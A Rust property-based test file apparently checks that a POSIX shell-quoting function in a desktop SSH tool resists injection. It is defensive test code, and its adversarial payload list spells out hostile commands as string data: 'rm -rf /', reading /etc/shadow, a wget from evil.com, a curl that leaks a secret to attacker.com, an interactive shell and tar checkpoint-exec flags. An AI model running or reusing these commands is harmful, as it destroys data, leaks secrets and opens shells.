use firesend_desktop::ssh::shell_quote_posix;
use proptest::prelude::*;

/// Evaluates a POSIX shell quoted token according to IEEE Std 1003.1 (POSIX.1-2017) shell tokenization.
/// Ensures:
/// 1. The token does not split into multiple words (no unquoted whitespace).
/// 2. No command execution or parameter expansion occurs (no unquoted `$`, `` ` ``, `;`, `&`, `|`, etc.).
/// 3. Returns the exact evaluated literal string.
fn evaluate_posix_shell_word(input: &str) -> Result<String, String> {
    let mut evaluated = String::new();
    let mut in_single_quote = false;
    let chars: Vec<char> = input.chars().collect();
    let mut i = 0;

    while i < chars.len() {
        let ch = chars[i];

        if in_single_quote {
            if ch == '\'' {
                // Closing single quote
                in_single_quote = false;
            } else {
                // Inside POSIX single quotes, every character is literal
                evaluated.push(ch);
            }
            i += 1;
        } else {
            // Outside single quotes
            if ch == '\'' {
                // Opening single quote
                in_single_quote = true;
                i += 1;
            } else if ch == '\\' {
                // Backslash escape outside quotes
                if i + 1 < chars.len() {
                    let next_ch = chars[i + 1];
                    evaluated.push(next_ch);
                    i += 2;
                } else {
                    return Err("Dangling trailing backslash".to_string());
                }
            } else if matches!(ch, ' ' | '\t' | '\n' | '\r') {
                return Err(format!("Unquoted whitespace detected (token split vulnerability): {ch:?}"));
            } else if matches!(ch, ';' | '&' | '|' | '$' | '`' | '(' | ')' | '<' | '>' | '!' | '{' | '}' | '*' | '?' | '[' | ']' | '"') {
                return Err(format!("Unquoted shell metacharacter detected (injection vulnerability): {ch:?}"));
            } else {
                return Err(format!("Unquoted character outside single quotes: {ch:?}"));
            }
        }
    }

    if in_single_quote {
        return Err("Unterminated single quote in output".to_string());
    }

    Ok(evaluated)
}

fn adversarial_payload_strategy() -> impl Strategy<Value = String> {
    prop_oneof![
        Just("rm -rf /".to_string()),
        Just("reboot".to_string()),
        Just("cat /etc/shadow".to_string()),
        Just("wget evil.com/p".to_string()),
        Just("$(rm -rf /)".to_string()),
        Just("`id`".to_string()),
        Just("; rm -rf * ;".to_string()),
        Just("&& curl http://attacker.com/leak?k=${SECRET}".to_string()),
        Just("|| shutdown -h now".to_string()),
        Just("\n/bin/sh -i\n".to_string()),
        Just("'; DROP TABLE profiles; --".to_string()),
        Just("\"'\"`\"'\"".to_string()),
    ]
}

proptest! {
    #![proptest_config(ProptestConfig::with_cases(5000))]

    #[test]
    fn test_arbitrary_string_roundtrips_cleanly(input in "\\PC*") {
        let quoted = shell_quote_posix(&input);

        // 1. Quoted string must start and end with single quote
        prop_assert!(quoted.starts_with('\''));
        prop_assert!(quoted.ends_with('\''));

        // 2. Must evaluate under POSIX sh rules to the exact original input string
        let evaluated = evaluate_posix_shell_word(&quoted)
            .map_err(|e| TestCaseError::fail(format!("POSIX sh evaluation failed on {quoted:?}: {e}")))?;
        prop_assert_eq!(evaluated, input);
    }

    #[test]
    fn test_adversarial_subshell_and_backtick_injection(
        prefix in "[a-zA-Z0-9_]{0,10}",
        payload in adversarial_payload_strategy(),
        suffix in "[a-zA-Z0-9_]{0,10}"
    ) {
        let cases = vec![
            format!("{prefix}$({payload}){suffix}"),
            format!("{prefix}`{payload}`{suffix}"),
            format!("{prefix}${{{payload}}}{suffix}"),
            format!("{prefix}; {payload} ;{suffix}"),
            format!("{prefix} && {payload} && {suffix}"),
            format!("{prefix} || {payload} || {suffix}"),
            format!("{prefix}\n{payload}\n{suffix}"),
            format!("{prefix}\r\n{payload}\r\n{suffix}"),
            format!("{prefix}\t{payload}\t{suffix}"),
        ];

        for raw in cases {
            let quoted = shell_quote_posix(&raw);
            let evaluated = evaluate_posix_shell_word(&quoted)
                .map_err(|e| TestCaseError::fail(format!("Adversarial injection broke escaping on {raw:?} -> {quoted:?}: {e}")))?;
            prop_assert_eq!(evaluated, raw);
        }
    }

    #[test]
    fn test_adversarial_leading_flags(
        flag in prop_oneof![
            Just("-rf"),
            Just("--no-preserve-root"),
            Just("-h"),
            Just("--help"),
            Just("-v"),
            Just("-o"),
            Just("--checkpoint=1"),
            Just("--checkpoint-action=exec=evil")
        ],
        filename in "[a-zA-Z0-9_.-]{1,20}"
    ) {
        let raw = format!("{flag} {filename}");
        let quoted = shell_quote_posix(&raw);

        // Must start with single quote, neutralizing option parser flags in POSIX sh
        prop_assert!(quoted.starts_with('\''));
        let evaluated = evaluate_posix_shell_word(&quoted)
            .map_err(|e| TestCaseError::fail(format!("Leading flag escaping failed on {raw:?}: {e}")))?;
        prop_assert_eq!(evaluated, raw);
    }

    #[test]
    fn test_adversarial_nested_and_unbalanced_quotes(
        quote_chars in "['\"`\\\\]{1,15}",
        padding in "[a-zA-Z0-9_-]{0,10}"
    ) {
        let raw = format!("{padding}{quote_chars}{padding}");
        let quoted = shell_quote_posix(&raw);

        let evaluated = evaluate_posix_shell_word(&quoted)
            .map_err(|e| TestCaseError::fail(format!("Nested quote escaping failed on {raw:?}: {e}")))?;
        prop_assert_eq!(evaluated, raw);
    }
}
